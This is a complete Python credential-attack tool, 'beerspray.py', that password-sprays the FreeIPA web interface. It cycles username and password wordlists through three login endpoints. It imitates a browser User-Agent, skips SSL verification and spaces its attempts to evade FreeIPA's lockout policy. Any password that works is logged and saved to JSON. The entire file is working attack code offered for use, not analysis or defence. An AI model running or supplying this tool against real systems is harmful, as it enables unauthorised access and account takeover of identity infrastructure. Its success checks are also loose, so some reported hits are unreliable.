#!/usr/bin/env python3
"""
FreeIPA UI Password Sprayer - Password sprayer for FreeIPA web interface

Usage:
    python3 beerspray.py --url https://dc1.legion.realm --userlist users.txt --passwordlist passwords.txt --delay 2 --tries 5
    python3 beerspray.py --url https://dc1.legion.realm --user admin --passwordlist passwords.txt --delay 100
"""

import argparse
import json
import logging
import os
import sys
import time
import random
from pathlib import Path
from typing import List, Dict, Any, Optional
import requests
from urllib.parse import urljoin, urlparse
import urllib3

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class FreeIPAUIPasswordSprayer:
    """Password sprayer for FreeIPA UI"""
    
    def __init__(self, base_url: str, username: str, wordlist: str = None, 
                 delay: float = 61.0, max_retries: int = 3, verify_ssl: bool = False):
        """
        Initialize password sprayer.
        :param base_url: Base URL of FreeIPA UI
        :param username: Username for attack
        :param wordlist: Path to password wordlist file
        :param delay: Delay between attempts (in seconds)
        :param max_retries: Maximum number of retries
        :param verify_ssl: SSL certificate verification
        """
        self.base_url = base_url.rstrip('/')
        self.username = username
        self.wordlist = wordlist
        self.delay = delay
        self.max_retries = max_retries
        self.verify_ssl = verify_ssl
        self.session = requests.Session()
        self.session.verify = verify_ssl
        self.logger = self._setup_logging()
        self.successful_passwords = []
        self.failed_attempts = 0
        
        # User-Agent to mimic browser
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
    
    def _setup_logging(self) -> logging.Logger:
        """Setup logging"""
        logger = logging.getLogger('FreeIPAUIPasswordSprayer')
        logger.setLevel(logging.INFO)
        
        if not logger.handlers:
            handler = logging.StreamHandler()
            formatter = logging.Formatter(
                '%(asctime)s - %(name)s - %(levelname)s - %(message)s'
            )
            handler.setFormatter(formatter)
            logger.addHandler(handler)
        
        return logger
    
    def load_wordlist(self) -> List[str]:
        """Load password wordlist"""
        if not self.wordlist:
            return []
        
        try:
            with open(self.wordlist, 'r', encoding='utf-8') as f:
                passwords = [line.strip() for line in f if line.strip()]
            self.logger.info(f"Loaded {len(passwords)} passwords from file {self.wordlist}")
            return passwords
        except FileNotFoundError:
            self.logger.error(f"Passwordlist file not found: {self.wordlist}")
            return []
        except Exception as e:
            self.logger.error(f"Error loading passwordlist: {e}")
            return []
    
    def load_usernames(self, usernames_file: str) -> List[str]:
        """Load username list"""
        try:
            with open(usernames_file, 'r', encoding='utf-8') as f:
                usernames = [line.strip() for line in f if line.strip()]
            self.logger.info(f"Loaded {len(usernames)} usernames from file {usernames_file}")
            return usernames
        except FileNotFoundError:
            self.logger.error(f"Usernames file not found: {usernames_file}")
            return []
        except Exception as e:
            self.logger.error(f"Error loading usernames: {e}")
            return []
    
    def check_ui_availability(self) -> bool:
        """Check FreeIPA UI availability"""
        try:
            response = self.session.get(self.base_url, timeout=10)
            if response.status_code == 200:
                self.logger.info(f"FreeIPA UI available: {self.base_url}")
                return True
            else:
                self.logger.warning(f"FreeIPA UI unavailable, status: {response.status_code}")
                return False
        except Exception as e:
            self.logger.error(f"Error checking UI availability: {e}")
            return False
    
    def get_login_page(self) -> Optional[str]:
        """Get login page and extract CSRF token"""
        try:
            response = self.session.get(self.base_url, timeout=10)
            if response.status_code == 200:
                # Look for CSRF token in HTML
                if 'csrf_token' in response.text:
                    # Simple attempt to extract CSRF token
                    import re
                    csrf_match = re.search(r'name="csrf_token"\s+value="([^"]+)"', response.text)
                    if csrf_match:
                        return csrf_match.group(1)
                return None
            return None
        except Exception as e:
            self.logger.error(f"Error getting login page: {e}")
            return None
    
    def attempt_login_method1(self, password: str) -> bool:
        """Login attempt via standard endpoint"""
        login_url = urljoin(self.base_url, '/ipa/session/login_password')
        
        # Get CSRF token
        csrf_token = self.get_login_page()
        
        # Login data
        login_data = {
            'user': self.username,
            'password': password
        }
        
        if csrf_token:
            login_data['csrf_token'] = csrf_token
        
        headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'X-Requested-With': 'XMLHttpRequest',
            'Referer': self.base_url
        }
        
        try:
            response = self.session.post(
                login_url,
                data=login_data,
                headers=headers,
                timeout=15,
                allow_redirects=False
            )
            
            # Check result
            if response.status_code == 200:
                # Check response content
                if 'error' not in response.text.lower() and 'invalid' not in response.text.lower():
                    return True
                else:
                    return False
            elif response.status_code == 302:
                # Redirect might indicate successful login
                return True
            else:
                return False
                
        except Exception as e:
            self.logger.error(f"Error during login attempt method 1: {e}")
            return False
    
    def attempt_login_method2(self, password: str) -> bool:
        """Login attempt via alternative endpoint"""
        login_url = urljoin(self.base_url, '/ipa/session/login')
        
        login_data = {
            'user': self.username,
            'password': password
        }
        
        headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'Referer': self.base_url
        }
        
        try:
            response = self.session.post(
                login_url,
                data=login_data,
                headers=headers,
                timeout=15,
                allow_redirects=False
            )
            
            # Check result
            if response.status_code in [200, 302]:
                # Check if there is a redirect to the main page
                if 'location' in response.headers:
                    location = response.headers['location']
                    if '/ipa/ui/' in location or '/ipa/' in location:
                        return True
                return False
            else:
                return False
                
        except Exception as e:
            self.logger.error(f"Error during login attempt method 2: {e}")
            return False
    
    def attempt_login_method3(self, password: str) -> bool:
        """Login attempt via API endpoint"""
        login_url = urljoin(self.base_url, '/ipa/session/login_password')
        
        login_data = {
            'user': self.username,
            'password': password,
            'version': '2.230'
        }
        
        headers = {
            'Content-Type': 'application/x-www-form-urlencoded',
            'Accept': 'application/json',
            'X-Requested-With': 'XMLHttpRequest'
        }
        
        try:
            response = self.session.post(
                login_url,
                data=login_data,
                headers=headers,
                timeout=15,
                allow_redirects=False
            )
            
            # Check result
            if response.status_code == 200:
                try:
                    json_response = response.json()
                    if 'error' not in json_response:
                        return True
                    else:
                        return False
                except:
                    # If not JSON, check text
                    if 'error' not in response.text.lower():
                        return True
                    else:
                        return False
            else:
                return False
                
        except Exception as e:
            self.logger.error(f"Error during login attempt method 3: {e}")
            return False
    
    def attempt_login(self, password: str) -> bool:
        """Login attempt with specified password"""
        for attempt in range(self.max_retries):
            try:
                self.logger.info(f"Login attempt for {self.username} with password: {password} (attempt {attempt + 1}/{self.max_retries})")
                
                # Try different login methods
                methods = [
                    self.attempt_login_method1,
                    self.attempt_login_method2,
                    self.attempt_login_method3
                ]
                
                for method in methods:
                    if method(password):
                        self.logger.info(f"✅ SUCCESS! Found working password for {self.username}: {password}")
                        self.successful_passwords.append(password)
                        return True
                
                self.logger.info(f"❌ Wrong password: {password}")
                self.failed_attempts += 1
                return False
                    
            except Exception as e:
                self.logger.error(f"Unexpected error during attempt {attempt + 1}: {e}")
                if attempt < self.max_retries - 1:
                    time.sleep(self.delay * 2)
                else:
                    self.failed_attempts += 1
                    return False
        
        return False
    
    def spray_passwords(self, passwords: List[str], max_tries: int = None) -> Dict[str, Any]:
        """Execute password sprayer"""
        # Limit passwords if max_tries is specified
        if max_tries and max_tries < len(passwords):
            original_count = len(passwords)
            passwords = passwords[:max_tries]
            self.logger.info(f"Limited to {max_tries} passwords (from {original_count} total)")
        
        self.logger.info(f"Starting password sprayer for user: {self.username}")
        self.logger.info(f"Number of passwords to check: {len(passwords)}")
        self.logger.info(f"Delay between attempts: {self.delay} sec")
        
        start_time = time.time()
        
        for i, password in enumerate(passwords, 1):
            self.logger.info(f"Progress: {i}/{len(passwords)} ({i/len(passwords)*100:.1f}%)")
            
            if self.attempt_login(password):
                # If working password found, we can stop
                self.logger.info("Working password found, stopping attack")
                break
            
            # Delay between attempts
            if i < len(passwords):
                time.sleep(self.delay)
        
        end_time = time.time()
        duration = end_time - start_time
        
        return {
            'username': self.username,
            'total_passwords': len(passwords),
            'successful_passwords': self.successful_passwords,
            'failed_attempts': self.failed_attempts,
            'duration': duration,
            'success_rate': len(self.successful_passwords) / len(passwords) * 100 if passwords else 0
        }
    
    def save_results(self, results: Dict[str, Any], output_file: str = None):
        """Save results"""
        if not output_file:
            output_file = f"freeipa_spray_results_{self.username}_{int(time.time())}.json"
        
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                json.dump(results, f, indent=2, ensure_ascii=False)
            self.logger.info(f"Results saved to file: {output_file}")
        except Exception as e:
            self.logger.error(f"Error saving results: {e}")
    
    def print_summary(self, results: Dict[str, Any]):
        """Print results summary"""
        print("\n" + "="*60)
        print("PASSWORD SPRAYER RESULTS")
        print("="*60)
        print(f"User: {results['username']}")
        print(f"Total passwords checked: {results['total_passwords']}")
        print(f"Failed attempts: {results['failed_attempts']}")
        print(f"Execution time: {results['duration']:.2f} sec")
        print(f"Success rate: {results['success_rate']:.1f}%")
        
        if results['successful_passwords']:
            print(f"\n✅ WORKING PASSWORDS FOUND:")
            for password in results['successful_passwords']:
                print(f"   - {password}")
        else:
            print(f"\n❌ No working passwords found")
        print("="*60)

def main():
    parser = argparse.ArgumentParser(
        description='FreeIPA UI Password Sprayer - Password sprayer for FreeIPA web interface',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Usage examples:
  python3 beerspray.py --url https://dc1.legion.realm --username admin --passwordlist passwords.txt
  python3 beerspray.py --url https://dc1.legion.realm --userlist users.txt --password qazwsx123
  python3 beerspray.py --url https://dc1.legion.realm --userlist users.txt --passwordlist passwords.txt --delay 100
  python3 beerspray.py --url https://ipa.freeipadc.lab --userlist test_users.txt --password qazwsx123 --tries 5
        """
    )
    
    parser.add_argument('--url', required=True, help='FreeIPA UI URL (e.g.: https://dc1.legion.realm)')
    parser.add_argument('--username', help='Single username for attack')
    parser.add_argument('--passwordlist', help='Path to password wordlist file')
    parser.add_argument('--password', help='Single password to check')
    parser.add_argument('--userlist', help='Path to username list file')
    parser.add_argument('--delay', type=float, default=61.0, help='Delay between attempts in seconds (default: 61.0 to respect FreeIPA lockout policy)')
    parser.add_argument('--max-retries', type=int, default=3, help='Maximum number of retries (default: 3)')
    parser.add_argument('--tries', type=int, help='Maximum number of passwords to try per user (default: all passwords)')
    parser.add_argument('--verify-ssl', action='store_true', help='SSL certificate verification')
    parser.add_argument('--output', help='File to save results')
    
    args = parser.parse_args()
    
    # Normalize URL - add /ipa/ui/ if not present
    if not args.url.endswith('/ipa/ui/') and not args.url.endswith('/ipa/ui'):
        if args.url.endswith('/'):
            args.url = args.url + 'ipa/ui/'
        else:
            args.url = args.url + '/ipa/ui/'
    elif args.url.endswith('/ipa/ui'):
        args.url = args.url + '/'
    
    # Check required parameters
    if not args.passwordlist and not args.password:
        print("❌ Error: Must specify either --passwordlist or --password")
        sys.exit(1)
    
    if not args.username and not args.userlist:
        print("❌ Error: Must specify either --username or --userlist")
        sys.exit(1)
    
    # Prepare password list
    passwords = []
    if args.password:
        passwords = [args.password]
    elif args.passwordlist:
        sprayer = FreeIPAUIPasswordSprayer(
            base_url=args.url,
            username=args.username or "admin",  # Default username for loading passwords
            wordlist=args.passwordlist,
            delay=args.delay,
            max_retries=args.max_retries,
            verify_ssl=args.verify_ssl
        )
        passwords = sprayer.load_wordlist()
        if not passwords:
            print("❌ Error: Failed to load passwords from passwordlist")
            sys.exit(1)
    else:
        print("❌ Error: Must specify passwords to check")
        sys.exit(1)
    
    # Prepare username list
    usernames = []
    if args.username:
        usernames = [args.username]
    elif args.userlist:
        sprayer = FreeIPAUIPasswordSprayer(
            base_url=args.url,
            username="admin",  # Default username for loading usernames
            wordlist=None,
            delay=args.delay,
            max_retries=args.max_retries,
            verify_ssl=args.verify_ssl
        )
        usernames = sprayer.load_usernames(args.userlist)
        if not usernames:
            print("❌ Error: Failed to load usernames from usernames file")
            sys.exit(1)
    
    # Check UI availability
    sprayer = FreeIPAUIPasswordSprayer(
        base_url=args.url,
        username="admin",  # Default username for checking UI
        wordlist=None,
        delay=args.delay,
        max_retries=args.max_retries,
        verify_ssl=args.verify_ssl
    )
    
    if not sprayer.check_ui_availability():
        print("❌ Error: FreeIPA UI unavailable")
        sys.exit(1)
    
    # Execute password sprayer for each username
    all_results = []
    for username in usernames:
        print(f"\n🔍 Testing username: {username}")
        
        # Create sprayer for this username
        user_sprayer = FreeIPAUIPasswordSprayer(
            base_url=args.url,
            username=username,
            wordlist=None,
            delay=args.delay,
            max_retries=args.max_retries,
            verify_ssl=args.verify_ssl
        )
        
        # Execute password sprayer
        results = user_sprayer.spray_passwords(passwords, args.tries)
        all_results.append(results)
        
        # Print results for this user
        user_sprayer.print_summary(results)
        
        # Save results for this user
        if args.output:
            user_sprayer.save_results(results, f"{args.output}_{username}.json")
        else:
            user_sprayer.save_results(results)
    
    # Print overall summary
    print("\n" + "="*60)
    print("OVERALL RESULTS SUMMARY")
    print("="*60)
    total_users = len(usernames)
    successful_users = sum(1 for r in all_results if r['successful_passwords'])
    print(f"Total users tested: {total_users}")
    print(f"Users with working passwords: {successful_users}")
    print(f"Success rate: {(successful_users/total_users*100):.1f}%")
    
    if successful_users > 0:
        print(f"\n✅ USERS WITH WORKING PASSWORDS:")
        for i, results in enumerate(all_results):
            if results['successful_passwords']:
                print(f"   {usernames[i]}: {', '.join(results['successful_passwords'])}")
    print("="*60)

if __name__ == '__main__':
    main()
